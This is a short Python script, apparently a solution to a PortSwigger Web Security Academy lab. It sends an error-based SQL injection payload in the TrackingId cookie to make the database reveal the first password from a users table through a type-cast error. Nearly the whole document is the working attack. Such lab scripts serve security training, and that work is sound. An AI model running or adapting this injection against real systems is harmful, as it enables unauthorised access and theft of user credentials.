import requests

session = requests.session()
url = 'https://0a13005703ea9a7482cfa1c100880008.web-security-academy.net/login'
get_response = session.get(url)
tracking_cookie = get_response.cookies['TrackingId']
payload = "' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--"
response = session.get(url, cookies={'TrackingId': payload})
print(response.text)